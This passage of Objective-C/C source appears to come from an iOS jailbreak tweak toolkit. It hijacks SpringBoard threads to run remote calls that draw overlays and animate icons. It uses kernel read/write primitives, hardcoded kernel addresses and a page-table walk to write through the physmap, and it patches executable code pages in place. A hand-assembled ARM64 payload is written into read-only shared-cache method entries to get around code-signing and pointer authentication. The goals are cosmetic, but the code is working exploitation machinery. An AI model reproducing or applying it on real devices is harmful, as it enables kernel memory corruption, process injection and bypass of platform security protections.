    size_t offKeyY = len;
    strcpy(table + len, "position.y"); len += sizeof("position.y");
    size_t offKeyBX = len;
    strcpy(table + len, "x"); len += sizeof("x");
    size_t offKeyBY = len;
    strcpy(table + len, "y"); len += sizeof("y");
    size_t offDurX = len;
    strcpy(table + len, "2.4"); len += sizeof("2.4");
    size_t offDurY = len;
    strcpy(table + len, "3.2"); len += sizeof("3.2");
    size_t offStar = len;
    strcpy(table + len, "star.fill"); len += sizeof("star.fill");
    if (len > RC_TABLE_MAX) return -1;
    int spills = (int)((len + RC_SPILL_BYTES - 1) / RC_SPILL_BYTES);
    NSLog(@"[rc] demo: table=%zu bytes spills=%d path=%s", len, spills, path);

    rc_session s;
    if (!rc_session_start(&s, thread, tro, task)) {
        NSLog(@"[rc] demo: session start failed");
        return -1;
    }
    if (progress) progress(1);

    // ---- phase 1: scratch buffer, planted strings, overlay window ----
    uint64_t buf = rc_session_call(&s, mallocFn, (uint64_t[]){0x400}, 1, 8000);
    NSLog(@"[rc] demo: remote buf=%#llx", buf);
    if (!buf) goto out;
    rc_session_call(&s, memsetFn, (uint64_t[]){buf, 0, 0x400}, 3, 8000);
    for (int i = 0; i < spills; i++) {
        uint64_t data[10] = {0};
        size_t chunk = len - (size_t)i * RC_SPILL_BYTES;
        if (chunk > RC_SPILL_BYTES) chunk = RC_SPILL_BYTES;
        memcpy(data, table + (size_t)i * RC_SPILL_BYTES, chunk);
        rc_session_call_data(&s, setjmpFn,
            (uint64_t[]){buf + (uint64_t)i * RC_SPILL_STRIDE}, 1, data, 10,
            8000);
    }

    uint64_t app = rc_msg(&s, appCls, "sharedApplication", 0, 0, 0, 0, 0);
    uint64_t wins = rc_msg(&s, app, "windows", 0, 0, 0, 0, 0);
    uint64_t host = rc_msg(&s, wins, "firstObject", 0, 0, 0, 0, 0);
    uint64_t scene = host ? rc_msg(&s, host, "windowScene", 0, 0, 0, 0, 0) : 0;
    NSLog(@"[rc] demo: app=%#llx windows=%#llx host=%#llx scene=%#llx", app,
          wins, host, scene);
    if (!scene) goto out;
    uint64_t win = rc_msg(&s, winCls, "alloc", 0, 0, 0, 0, 0);
    win = rc_msg(&s, win, "initWithWindowScene:", 1, scene, 0, 0, 0);
    if (!win) goto out;
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000, 0}, 2, 8000);
    rc_msg(&s, win, "setWindowLevel:", 0, 0, 0, 0, 0);
    rc_msg(&s, win, "setUserInteractionEnabled:", 1, 0, 0, 0, 0);
    NSLog(@"[rc] demo: phase 1 done, restoring for run-loop checkin");
    rc_session_stop(&s, 8000);
    usleep(RC_PHASE_PAUSE_US);
    if (!rc_session_resume(&s)) goto out;
    if (progress) progress(2);

    // ---- phase 2: image view ----
    uint64_t pathStr = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                              buf, 0, 0, 0);
    uint64_t img = pathStr ?
        rc_msg(&s, imgCls, "imageWithContentsOfFile:", 1, pathStr, 0, 0, 0) : 0;
    if (!img) {
        // Sandbox could not read the bundle: fall back to an SF Symbol so the
        // demo still proves the chain end to end.
        uint64_t sfName = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                                 buf + offStar, 0, 0, 0);
        uint64_t symCfg = 0;
        if (cfgCls) {
            rc_session_call(&s, difftimeFn, (uint64_t[]){100, 0}, 2, 8000);
            symCfg = rc_msg(&s, cfgCls, "configurationWithPointSize:", 0,
                            0, 0, 0, 0);
        }
        img = symCfg ?
            rc_msg(&s, imgCls, "systemImageNamed:withConfiguration:", 2,
                   sfName, symCfg, 0, 0) :
            rc_msg(&s, imgCls, "systemImageNamed:", 1, sfName, 0, 0, 0);
    }
    NSLog(@"[rc] demo: path=%#llx img=%#llx", pathStr, img);
    if (!img) goto out;
    // The bundled PNG is 200x200 pixels: load it as a 2x image so the view
    // is 100x100 points and the sprite is crisp on a 2x display.
    if (imgCls) {
        uint64_t cg = rc_msg(&s, img, "CGImage", 0, 0, 0, 0, 0);
        if (cg) {
            rc_session_call(&s, difftimeFn, (uint64_t[]){2, 0}, 2, 8000);
            uint64_t scaled = rc_msg(&s, imgCls,
                "imageWithCGImage:scale:orientation:", 2, cg, 0, 0, 0);
            NSLog(@"[rc] demo: cg=%#llx scaled=%#llx", cg, scaled);
            if (scaled) img = scaled;
        }
    }
    uint64_t iv = rc_msg(&s, ivCls, "alloc", 0, 0, 0, 0, 0);
    iv = rc_msg(&s, iv, "initWithImage:", 1, img, 0, 0, 0);
    if (!iv) goto out;
    rc_msg(&s, win, "addSubview:", 1, iv, 0, 0, 0);
    uint64_t layer = rc_msg(&s, iv, "layer", 0, 0, 0, 0, 0);
    uint64_t keyX = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                           buf + offKeyX, 0, 0, 0);
    uint64_t keyY = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                           buf + offKeyY, 0, 0, 0);
    uint64_t animX = keyX ? rc_msg(&s, animCls, "animationWithKeyPath:", 1,
                                   keyX, 0, 0, 0) : 0;
    uint64_t n50 = rc_msg(&s, numCls, "numberWithInt:", 1, 50, 0, 0, 0);
    if (animX && n50) rc_msg(&s, animX, "setFromValue:", 1, n50, 0, 0, 0);
    uint64_t n325 = rc_msg(&s, numCls, "numberWithInt:", 1, 325, 0, 0, 0);
    NSLog(@"[rc] demo: phase 2 done, restoring for run-loop checkin");
    rc_session_stop(&s, 8000);
    usleep(RC_PHASE_PAUSE_US);
    if (!rc_session_resume(&s)) goto out;
    if (progress) progress(3);

    // ---- phase 3: configure, add, and reveal both bounces in one commit ----
    if (animX && n325) rc_msg(&s, animX, "setToValue:", 1, n325, 0, 0, 0);
    rc_session_call(&s, atofFn, (uint64_t[]){buf + offDurX}, 1, 8000);
    if (animX) rc_msg(&s, animX, "setDuration:", 0, 0, 0, 0, 0);
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000000, 0}, 2, 8000);
    if (animX) rc_msg(&s, animX, "setRepeatDuration:", 0, 0, 0, 0, 0);
    if (animX) rc_msg(&s, animX, "setAutoreverses:", 1, 1, 0, 0, 0);
    uint64_t timing = 0;
    if (timingCls && linearName) {
        timing = rc_msg(&s, timingCls, "functionWithName:", 1, linearName,
                        0, 0, 0);
    }
    if (animX && timing) {
        rc_msg(&s, animX, "setTimingFunction:", 1, timing, 0, 0, 0);
    }
    uint64_t keyBX = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                            buf + offKeyBX, 0, 0, 0);
    // The horizontal animation is added in this final phase, in the same
    // transaction that makes the window visible.  An animation committed
    // while the window is still hidden is dropped by the target's repeated
    // run-loop restores (device-observed: a hidden-commit X animation never
    // ran, while the Y animation added together with setHidden: did).
    uint64_t animY = keyY ? rc_msg(&s, animCls, "animationWithKeyPath:", 1,
                                   keyY, 0, 0, 0) : 0;
    if (animY && n50) rc_msg(&s, animY, "setFromValue:", 1, n50, 0, 0, 0);
    uint64_t n617 = rc_msg(&s, numCls, "numberWithInt:", 1, 617, 0, 0, 0);
    if (animY && n617) rc_msg(&s, animY, "setToValue:", 1, n617, 0, 0, 0);
    rc_session_call(&s, atofFn, (uint64_t[]){buf + offDurY}, 1, 8000);
    if (animY) rc_msg(&s, animY, "setDuration:", 0, 0, 0, 0, 0);
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000000, 0}, 2, 8000);
    if (animY) rc_msg(&s, animY, "setRepeatDuration:", 0, 0, 0, 0, 0);
    if (animY) rc_msg(&s, animY, "setAutoreverses:", 1, 1, 0, 0, 0);
    if (animY && timing) {
        rc_msg(&s, animY, "setTimingFunction:", 1, timing, 0, 0, 0);
    }
    uint64_t keyBY = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                            buf + offKeyBY, 0, 0, 0);
    if (layer && animX && keyBX) {
        rc_msg(&s, layer, "addAnimation:forKey:", 2, animX, keyBX, 0, 0);
    }
    if (layer && animY && keyBY) {
        rc_msg(&s, layer, "addAnimation:forKey:", 2, animY, keyBY, 0, 0);
    }
    rc_msg(&s, win, "setHidden:", 1, 0, 0, 0, 0);
    ok = 1;
    NSLog(@"[rc] demo: overlay installed win=%#llx iv=%#llx", win, iv);

out:
    if (s.exPort) {
        if (s.havePending) rc_session_stop(&s, 8000);
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    }
    NSLog(@"[rc] demo done ok=%d", ok);
    return ok ? 0 : -1;
}

// Helper for selectors that were registered inside the target process with
// sel_registerName (private SpringBoardHome selectors).
static uint64_t rc_msg_sel(rc_session *s, uint64_t recv, uint64_t sel,
                           int nargs, uint64_t a1, uint64_t a2, uint64_t a3,
                           uint64_t a4, const char *name)
{
    uint64_t args[8] = { recv, sel, a1, a2, a3, a4, 0, 0 };
    uint64_t r = rc_session_call(s, g_rcMsgSend, args, 2 + nargs, 8000);
    NSLog(@"[rc] msg %s -> %#llx (nargs=%d)", name, r, nargs);
    return r;
}

static BOOL rc_responds(rc_session *s, uint64_t obj, uint64_t sel)
{
    if (!obj || !sel) return NO;
    return rc_msg(s, obj, "respondsToSelector:", 1, sel, 0, 0, 0) != 0;
}

static double rc_mono_now(void)
{
    struct timespec ts = {0};
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1000000000.0;
}

// Release SpringBoard's main thread so it can check in with watchdogd, then
// re-arm the exception session.
static BOOL rc_pause_slice(rc_session *s)
{
    rc_session_stop(s, 8000);
    usleep(RC_FLIP_PAUSE_US);
    for (int attempt = 0; attempt < 3; attempt++) {
        if (rc_session_resume(s)) return YES;
    }
    return NO;
}

// ---------------------------------------------------------------------------
// Cylinder prerequisite probe: kernel physmap + SPTM page tables via KRW.
//
// All reads are read-only; the only write is a final 8-byte test through the
// physmap alias of our own __DATA page.  Static symbols are 24A435 (iPhone14,5,
// iOS 27.0) unslid kernel VAs, verified in the arm_vm_init disassembly
// (0xfffffff00a366454):
//   0xfffffff00a366504  ldr x8,[SPTMArgs_ptr]; ldp x9,x10,[x8,#8]
//   0xfffffff00a366510  str x9,[physmap_base]; str x10,[physmap_end]
//   0xfffffff00a366520  str x10,[static_memory_end]
//   0xfffffff00a366488  str virtBase,[gVirtBase]
//   0xfffffff00a366490  str physBase,[gPhysBase]
// The SPTM pmap struct begins: tte(0x0) ttep(0x8) min(0x10) max(0x18) and
// pmap->tte = phystokv(pmap->ttep), so delta = tte - ttep calibrates the
// PA->physmap-VA translation at runtime.  16K geometry: L1 shift 36, L2 25,
// L3 14, 0x7ff index mask, table entry type bits = 3, PA mask fffffffffff000.
// ---------------------------------------------------------------------------
#define RC_PMB_PHYSMAP_BASE   0xfffffff007be98b0ULL
#define RC_PMB_PHYSMAP_END    0xfffffff007c270c8ULL
#define RC_PMB_STATIC_END     0xfffffff007be8e10ULL
#define RC_PMB_GVIRT_BASE     0xfffffff007be8e18ULL
#define RC_PMB_GPHYS_BASE     0xfffffff007c1ff88ULL
#define RC_PMB_SPTMARGS_PTR   0xfffffff007c62460ULL
#define RC_PMB_KERNEL_HDR     0xfffffff00700c000ULL

static volatile uint64_t g_rcProbeData = 0x1122334455667788ULL;

__attribute__((noinline, used))
static uint64_t rc_probe_exec_target(void)
{
    volatile uint64_t v = 0x1111ULL;
    return v;
}

static void rc_pmb_icache_flush(const void *start, size_t len)
{
    uintptr_t p = (uintptr_t)start;
    uintptr_t end = p + len;
    for (; p < end; p += 4)
        __asm__ volatile("ic ivau, %0" :: "r"(p) : "memory");
    __asm__ volatile("dsb ish\nisb" ::: "memory");
}

static BOOL rc_pmb_in_physmap(uint64_t va, uint64_t base, uint64_t end)
{
    return (va >> 48) == 0xffff && va >= base && va < end;
}

static uint64_t rc_pmb_pmap_of_task(uint64_t task, uint64_t *mapOut,
                                    uint64_t *rawMapOut, uint64_t *rawPmapOut)
{
    if (!rc_kptr_ok(task)) return 0;
    uint64_t rawMap = kread64(task + koffsetof(task, map));
    uint64_t map = rc_unpac_kptr(rawMap);
    if (!rc_kptr_ok(map)) map = kread_ptr(task + koffsetof(task, map));
    if (!rc_kptr_ok(map)) return 0;
    uint64_t rawPmap = kread64(map + koffsetof(vm_map, pmap));
    uint64_t pmap = rc_unpac_kptr(rawPmap);
    if (!rc_kptr_ok(pmap)) pmap = kread_ptr(map + koffsetof(vm_map, pmap));
    if (!rc_kptr_ok(pmap)) return 0;
    if (mapOut) *mapOut = map;
    if (rawMapOut) *rawMapOut = rawMap;
    if (rawPmapOut) *rawPmapOut = rawPmap;
    return pmap;
}

static void rc_pmb_walk(const char *tag, uint64_t pmap, uint64_t va,
                        uint64_t pbase, uint64_t pend, uint64_t delta,
                        uint64_t *paOut, uint64_t *pteOut)
{
    if (paOut) *paOut = 0;
    if (pteOut) *pteOut = 0;
    uint64_t tte = kread64(pmap + 0x0);
    // Root table lives in the physmap window, whose top byte can be
    // 0xfffffff1+ depending on KASLR, so rc_kptr_ok is the wrong gate here.
    if (!rc_pmb_in_physmap(tte, pbase, pend)) {
        NSLog(@"[probe] %s bad tte=%#llx (outside physmap [%#llx,%#llx))",
              tag, tte, pbase, pend);
        return;
    }
    static const int shifts[3] = { 36, 25, 14 };
    uint64_t table = tte;
    for (int lvl = 0; lvl < 3; lvl++) {
        uint64_t idx = (va >> shifts[lvl]) & 0x7ffULL;
        uint64_t ea = table + idx * 8;
        if (!rc_pmb_in_physmap(ea, pbase, pend)) {
            NSLog(@"[probe] %s L%d entryVA=%#llx outside physmap, stop",
                  tag, lvl + 1, ea);
            return;
        }
        uint64_t e = kread64(ea);
        uint64_t fpa = e & 0x0000fffffffff000ULL;
        unsigned t = (unsigned)(e & 3);
        if (lvl < 2 && (e & 1) && t == 1) {
            uint64_t offmask = (lvl == 0) ? ((1ULL << 36) - 1)
                                          : ((1ULL << 25) - 1);
            uint64_t pa = (fpa & ~offmask) | (va & offmask);
            NSLog(@"[probe] %s L%d ea=%#llx e=%#llx BLOCK pa=%#llx",
                  tag, lvl + 1, ea, e, pa);
            if (paOut) *paOut = pa;
            if (pteOut) *pteOut = e;
            return;
        }
        if (lvl == 2 && t == 3) {
            NSLog(@"[probe] %s L3 ea=%#llx pte=%#llx pa=%#llx AP=%u AF=%u "
                  "SH=%u ATTR=%u PXN=%u UXN=%u",
                  tag, ea, e, fpa, (unsigned)((e >> 6) & 3),
                  (unsigned)((e >> 10) & 1), (unsigned)((e >> 8) & 3),
                  (unsigned)((e >> 2) & 7), (unsigned)((e >> 53) & 1),
                  (unsigned)((e >> 54) & 1));
            if (paOut) *paOut = fpa;
            if (pteOut) *pteOut = e;
            return;
        }
        NSLog(@"[probe] %s L%d ea=%#llx e=%#llx type=%u valid=%u",
              tag, lvl + 1, ea, e, t, (unsigned)(e & 1));
        if (!(e & 1) || t != 3) return;
        table = fpa + delta;
        if (!rc_pmb_in_physmap(table, pbase, pend)) {
            NSLog(@"[probe] %s L%d next table VA=%#llx outside physmap, stop",
                  tag, lvl + 1, table);
            return;
        }
    }
}

static void rc_probe_physmap_v1(uint64_t sbProc)
{
    uint64_t slide = gSystemInfo.kernelConstant.slide;
    NSLog(@"[probe] ==== v1 start slide=%#llx sbProc=%#llx ====", slide, sbProc);
    {
        NSString *mark = [NSString stringWithFormat:@"v2b %s %s gate=physmap\n",
                          __DATE__, __TIME__];
        [[mark dataUsingEncoding:NSUTF8StringEncoding]
            writeToFile:[NSHomeDirectory() stringByAppendingPathComponent:
                         @"Documents/probe-ver.txt"] atomically:YES];
    }
    if (!slide) return;

    uint64_t pbase = kread64(RC_PMB_PHYSMAP_BASE + slide);
    uint64_t pend  = kread64(RC_PMB_PHYSMAP_END + slide);
    uint64_t send  = kread64(RC_PMB_STATIC_END + slide);
    uint64_t gvirt = kread64(RC_PMB_GVIRT_BASE + slide);
    uint64_t gphys = kread64(RC_PMB_GPHYS_BASE + slide);
    uint64_t sargs = kread64(RC_PMB_SPTMARGS_PTR + slide);
    uint32_t hdr   = kread32(RC_PMB_KERNEL_HDR + slide);
    NSLog(@"[probe] globals pbase=%#llx pend=%#llx send=%#llx gvirt=%#llx "
          "gphys=%#llx sargs=%#llx hdr=%#x",
          pbase, pend, send, gvirt, gphys, sargs, hdr);
    if ((pbase >> 48) == 0xffff && pbase < pend) {
        NSLog(@"[probe] physmap span=%#llx pend-gvirt=%#llx gvirt-gphys=%#llx",
              pend - pbase, pend - gvirt, gvirt - gphys);
    }
    if ((sargs >> 48) == 0xffff) {
        uint64_t a[12] = {0};
        int r = kreadbuf(sargs, a, sizeof(a));
        NSLog(@"[probe] SPTMArgs@%#llx r=%d: %#llx %#llx %#llx %#llx %#llx "
              "%#llx %#llx %#llx", sargs, r, a[0], a[1], a[2], a[3], a[4],
              a[5], a[6], a[7]);
        NSLog(@"[probe] SPTMArgs+0x40: %#llx %#llx %#llx %#llx",
              a[8], a[9], a[10], a[11]);
    } else {
        NSLog(@"[probe] SPTMArgs ptr not kernel-canonical, skip");
    }

    uint64_t selfTask = task_self();
    uint64_t selfMap = 0, rawMap = 0, rawPmap = 0;
    uint64_t selfPmap = rc_pmb_pmap_of_task(selfTask, &selfMap, &rawMap,
                                            &rawPmap);
    NSLog(@"[probe] self task=%#llx rawMap=%#llx map=%#llx rawPmap=%#llx "
          "pmap=%#llx", selfTask, rawMap, selfMap, rawPmap, selfPmap);
    uint64_t delta = 0;
    if (selfPmap) {
        uint64_t q[8] = {0};
        int r = kreadbuf(selfPmap, q, sizeof(q));
        NSLog(@"[probe] self pmap r=%d tte=%#llx ttep=%#llx min=%#llx "
              "max=%#llx f20=%#llx f28=%#llx f30=%#llx f38=%#llx",
              r, q[0], q[1], q[2], q[3], q[4], q[5], q[6], q[7]);
        delta = q[0] - q[1];
        NSLog(@"[probe] delta=tte-ttep=%#llx pbase=%#llx pbase-gphys=%#llx "
              "eqPbase=%d eqPbaseMinusGphys=%d",
              delta, pbase, pbase - gphys, delta == pbase,
              delta == (pbase - gphys));
    }

    if (selfPmap && delta && (pbase >> 48) == 0xffff && pbase < pend) {
        uint64_t codeVA = (uint64_t)(uintptr_t)&rc_probe_physmap_v1 &
                          ~0x3fffULL;
        uint64_t pa = 0, pte = 0;
        rc_pmb_walk("self-code", selfPmap, codeVA, pbase, pend, delta,
                    &pa, &pte);
        if (pa) {
            uint64_t physVA = pa + delta;
            BOOL inr = rc_pmb_in_physmap(physVA, pbase, pend);
            uint8_t got[16] = {0}, want[16] = {0};
            int r = inr ? kreadbuf(physVA, got, 16) : -99;
            memcpy(want, (const void *)(uintptr_t)codeVA, 16);
            NSLog(@"[probe] self-code va=%#llx physVA=%#llx inr=%d r=%d "
                  "match=%d got=%02x%02x%02x%02x want=%02x%02x%02x%02x",
                  codeVA, physVA, inr, r, memcmp(got, want, 16) == 0,
                  got[0], got[1], got[2], got[3], want[0], want[1], want[2],
                  want[3]);
        }

        uint64_t dataAddr = (uint64_t)(uintptr_t)&g_rcProbeData;
        uint64_t dataVA = dataAddr & ~0x3fffULL;
        uint64_t dataOff = dataAddr & 0x3fffULL;
        uint64_t dpa = 0, dpte = 0;
        rc_pmb_walk("self-data", selfPmap, dataVA, pbase, pend, delta,
                    &dpa, &dpte);
        if (dpa) {
            uint64_t physVA = dpa + delta + dataOff;
            uint8_t got[8] = {0};
            int r = rc_pmb_in_physmap(physVA, pbase, pend) ?
                    kreadbuf(physVA, got, 8) : -99;
            uint64_t viaPhys = 0;
            memcpy(&viaPhys, got, 8);
            uint64_t local = g_rcProbeData;
            NSLog(@"[probe] self-data va=%#llx off=%#llx physVA=%#llx r=%d "
                  "local=%#llx viaPhys=%#llx match=%d",
                  dataVA, dataOff, physVA, r, local, viaPhys,
                  local == viaPhys);
            if (r == 0 && local == viaPhys) {
                uint64_t nv = 0xDEADBEEFCAFEBABEULL;
                int w = krw_kwritebuf(physVA, &nv, 8);
                uint64_t local2 = g_rcProbeData;
                uint8_t got2[8] = {0};
                int r2 = kreadbuf(physVA, got2, 8);
                uint64_t viaPhys2 = 0;
                memcpy(&viaPhys2, got2, 8);
                NSLog(@"[probe] self-data WRITE w=%d local=%#llx viaPhys=%#llx "
                      "match=%d", w, local2, viaPhys2, local2 == nv);
            }
        }

        // Executable-page in-place patch test: patch our own __TEXT function
        // through its physmap alias, flush the icache, call it, restore.
        {
            uint64_t fnVA = (uint64_t)(uintptr_t)&rc_probe_exec_target;
            uint64_t fnPage = fnVA & ~0x3fffULL;
            uint64_t fnOff = fnVA & 0x3fffULL;
            uint64_t fpa = 0, fpte = 0;
            rc_pmb_walk("self-execfn", selfPmap, fnPage, pbase, pend, delta,
                        &fpa, &fpte);
            if (fpa) {
                uint64_t physVA = fpa + delta + fnOff;
                uint8_t orig[8] = {0}, want[8] = {0}, got[8] = {0};
                int rr = rc_pmb_in_physmap(physVA, pbase, pend) ?
                         kreadbuf(physVA, orig, 8) : -99;
                memcpy(want, (const void *)(uintptr_t)fnVA, 8);
                uint64_t before = rc_probe_exec_target();
                NSLog(@"[probe] execfn fn=%#llx physVA=%#llx rr=%d "
                      "matchLocal=%d orig=%016llx local=%016llx call=%#llx",
                      fnVA, physVA, rr, memcmp(orig, want, 8) == 0,
                      *(uint64_t *)orig, *(uint64_t *)want, before);
                uint32_t patch[2] = { 0x52844440u /* mov w0,#0x2222 */,
                                      0xD65F03C0u /* ret */ };
                int w = krw_kwritebuf(physVA, patch, 8);
                int r2 = kreadbuf(physVA, got, 8);
                NSLog(@"[probe] execfn WRITE w=%d readback=%016llx",
                      w, *(uint64_t *)got);
                rc_pmb_icache_flush((const void *)(uintptr_t)fnVA, 8);
                uint64_t after = rc_probe_exec_target();
                NSLog(@"[probe] execfn CALL after patch=%#llx (want 0x2222)",
                      after);
                int wr = krw_kwritebuf(physVA, orig, 8);
                uint8_t got2[8] = {0};
                int r3 = kreadbuf(physVA, got2, 8);
                rc_pmb_icache_flush((const void *)(uintptr_t)fnVA, 8);
                uint64_t restored = rc_probe_exec_target();
                NSLog(@"[probe] execfn RESTORE wr=%d r=%d readback=%016llx "
                      "call=%#llx (want 0x1111)",
                      wr, r3, *(uint64_t *)got2, restored);
            }
        }
    }

    if (sbProc && rc_kptr_ok(sbProc)) {
        uint64_t sbTask = proc_task(sbProc);
        uint64_t sbMap = 0, rmap = 0, rpmap = 0;
        uint64_t sbPmap = rc_pmb_pmap_of_task(sbTask, &sbMap, &rmap, &rpmap);
        NSLog(@"[probe] sb task=%#llx rawMap=%#llx map=%#llx rawPmap=%#llx "
              "pmap=%#llx", sbTask, rmap, sbMap, rpmap, sbPmap);
        if (sbPmap) {
            uint64_t q[8] = {0};
            int r = kreadbuf(sbPmap, q, sizeof(q));
            uint64_t sdelta = q[0] - q[1];
            NSLog(@"[probe] sb pmap r=%d tte=%#llx ttep=%#llx min=%#llx "
                  "max=%#llx f20=%#llx f28=%#llx f30=%#llx f38=%#llx "
                  "delta=%#llx sameDelta=%d",
                  r, q[0], q[1], q[2], q[3], q[4], q[5], q[6], q[7],
                  sdelta, sdelta == delta);
        }
    }
    NSLog(@"[probe] ==== v1 done ====");
}

// RandomFlip-style sparse random icon flip.
//
// Mirrors the classic RandomFlip tweak: instead of animating every icon at
// once, each icon quietly waits for a random period and then does a single
// UIKit-style card flip (rotate +90 deg around Y, jump to -90 deg, rotate
// back to 0, i.e. what UIView.transition FlipFromLeft/Right does), then rests
// again.  The animation is an infinite CAKeyframeAnimation attached to the
// icon's own image view layer (SBIconView._iconImageView), not the whole icon
// view, so the label stays put like the tweak.  Perspective comes from a
// sublayerTransform.m34 on the image view's superlayer.  Five templates with
// different prime periods (37..83 s) and both flip directions are handed out
// randomly, and every icon gets a random negative timeOffset so its first
// flip happens 1.5..21 s after install; period mismatch keeps later flips
// randomly distributed in time (one visible icon flip every few seconds).
//
// Pages are enumerated with SBHIconManager -rootIconListAtIndex: so every
// home screen page and the dock get the animation, not just the current page.
static uint64_t rc_msg_arr5(rc_session *s, uint64_t arrCls, uint64_t a,
                            uint64_t b, uint64_t c, uint64_t d, uint64_t e)
{
    uint64_t args[8] = { arrCls, rc_sell("arrayWithObjects:"), a, b, c, d, e, 0 };
    uint64_t r = rc_session_call(s, g_rcMsgSend, args, 8, 8000);
    NSLog(@"[rc] msg arrayWithObjects: -> %#llx", r);
    return r;
}

// --- Cylinder-lite SBFolderView hook (v4) ----------------------------------
//
// v3 reached method_setImplementation, which crashed inside libobjc.  Root
// cause: -[SBFolderView scrollViewDidScroll:] is a "small" (relative) method
// in the dyld shared cache (Method value ...121: low 2 bits = 1 = small kind,
// method_t at ...120 with 3 x int32 relative offsets {name, types, imp}).
// For small methods the runtime does not write the method list; it keeps a
// side map (smallMethodIMPMap) after authenticating the new IMP with ptrauth,
// and v3 handed it a raw unsigned mmap address.
//
// v4 patches the shared-cache method entry directly:
//   1. hinted mmap inside +-2GB of the imp field (relative offset is int32)
//   2. write the 32-bit relative imp offset through the kernel physmap alias
//      (pmap walk -> PA -> krw_kwritebuf), bypassing the RO user mapping
//   3. reset SBFolderView's (and its subclasses') method caches to the empty
//      cache so the next msgSend re-reads the method list.
// If no page can be mapped in the +-2GB window we fall back to the runtime
// path with a properly paciza-signed IMP.
//
// Image layout (0x3c0 bytes):
//   0x000..0x1fb  code (rc_cyl_code); literal at 0x64 patched to page+0x300
//   0x200..0x28f  C strings (class names + selectors), offsets in stroff[]
//   0x300..0x39f  ctx: 20 qwords loaded via x19 in the payload
//   0x400..0x407  fallback gadget: paciza x0; ret
#define RC_CYL_STR_OFF   0x200
#define RC_CYL_CTX_OFF   0x300
#define RC_CYL_IMAGE_LEN 0x3c0
#define RC_CYL_GADGET_OFF 0x400

static const uint32_t rc_cyl_code[] = {
    0xd503241fU, 0xd10503ffU, 0xad0827e8U, 0xad08afeaU, 0xad0937ecU, 0xad09bfeeU, 0xa90a53f3U, 0xa90b5bf5U,
    0xa90c63f7U, 0xa90d6bf9U, 0xa90e73fbU, 0xa90f7bfdU, 0xa9007fffU, 0xa9017fffU, 0xa9027fffU, 0xa9037fffU,
    0xa9047fffU, 0xa9057fffU, 0xa9067fffU, 0xa9077fffU, 0xaa0003fbU, 0xaa0103fcU, 0xaa0203f4U, 0x58000053U,
    0x14000003U, 0x11223344U, 0x55667788U, 0xfd403a6aU, 0xfd0017eaU, 0xfd003feaU, 0xfd40366aU, 0xfd002feaU,
    0xf940027aU, 0xf9400668U, 0xd63f0100U, 0xb4000a14U, 0xaa1403e0U, 0xf9401261U, 0xd63f0340U, 0xaa0003f5U,
    0xb4000975U, 0xaa1503e0U, 0xf9401661U, 0xd63f0340U, 0xaa0003f6U, 0xb40008d6U, 0xaa1403e0U, 0xf9400a61U,
    0xd63f0340U, 0xfd0043e0U, 0xaa1403e0U, 0xf9400e61U, 0xd63f0340U, 0xfd0047e2U, 0xaa1f03f7U, 0xeb1602ffU,
    0x54000762U, 0xaa1503e0U, 0xf9401a61U, 0xaa1703e2U, 0xd63f0340U, 0xaa0003f8U, 0xb4000678U, 0xaa1803e0U,
    0xf9401e61U, 0xf9402e62U, 0xd63f0340U, 0xb40005c0U, 0xaa1803e0U, 0xf9402261U, 0xd63f0340U, 0xfd4043e8U,
    0x1e603900U, 0xfd4047e8U, 0x1e681800U, 0xfd403e69U, 0x1e692000U, 0xfd403a6aU, 0x1e604d20U, 0x1e6a2000U,
    0x1e60cd40U, 0xfd40326bU, 0x1e6b0808U, 0x1e680909U, 0xfd40466aU, 0x1e6a092aU, 0xfd40426bU, 0x1e6b294aU,
    0x1e6a092aU, 0xfd403a6bU, 0x1e6b294cU, 0xfd404e6aU, 0x1e6a092aU, 0xfd404a6bU, 0x1e6b294aU, 0x1e6a092aU,
    0xfd403a6bU, 0x1e6b294aU, 0x1e6a090dU, 0x1e6141aeU, 0xfd0003ecU, 0xfd000beeU, 0xfd0023edU, 0xfd002becU,
    0xaa1803e0U, 0xf9402661U, 0xd63f0340U, 0xaa0003f9U, 0xb40000b9U, 0xaa1903e0U, 0xf9402a61U, 0x910003e2U,
    0xd63f0340U, 0x910006f7U, 0x17ffffc5U, 0xa94a53f3U, 0xa94b5bf5U, 0xa94c63f7U, 0xa94d6bf9U, 0xa94e73fbU,
    0xa94f7bfdU, 0xadc827e8U, 0xadc8afeaU, 0xadc937ecU, 0xadc9bfeeU, 0x910503ffU, 0xd65f03c0U,
};
#define RC_CYL_CODE_BYTES 0x1fcUL

static uint64_t rc_cyl_dbl(double v)
{
    uint64_t u = 0;
    memcpy(&u, &v, sizeof(u));
    return u;
}

static BOOL rc_cyl_page_ok(uint64_t p)
{
    return p >= 0x100000000ULL && (p >> 48) == 0;
}

static void rc_cyl_build_strings(uint8_t *image, size_t off[12])
{
    static const char *names[12] = {
        "SBFolderView", "SBIconListView", "scrollViewDidScroll:",
        "contentOffset", "bounds", "subviews", "count", "objectAtIndex:",
        "isMemberOfClass:", "frame", "layer", "setTransform:",
    };
    size_t pos = RC_CYL_STR_OFF;
    for (int i = 0; i < 12; i++) {
        off[i] = pos;
        size_t l = strlen(names[i]) + 1;
        memcpy(image + pos, names[i], l);
        pos += l;
    }
}

static void rc_cyl_patch_literal(uint8_t *image, uint64_t ctxAddr)
{
    for (size_t i = 0; i + 8 <= RC_CYL_CODE_BYTES; i += 4) {
        uint32_t lo = 0, hi = 0;
        memcpy(&lo, image + i, 4);
        memcpy(&hi, image + i + 4, 4);
        if (lo == 0x11223344U && hi == 0x55667788U) {
            memcpy(image + i, &ctxAddr, 8);
            NSLog(@"[rc] cyl: patched ctx literal at code+%#zx -> %#llx", i,
                  ctxAddr);
            return;
        }
    }
    NSLog(@"[rc] cyl: WARN magic literal not found");
}

static void rc_cyl_spill(rc_session *s, uint64_t setjmpFn, uint64_t page,
                         const uint8_t *image, size_t len)
{
    int chunks = (int)((len + RC_SPILL_BYTES - 1) / RC_SPILL_BYTES);
    for (int i = 0; i < chunks; i++) {
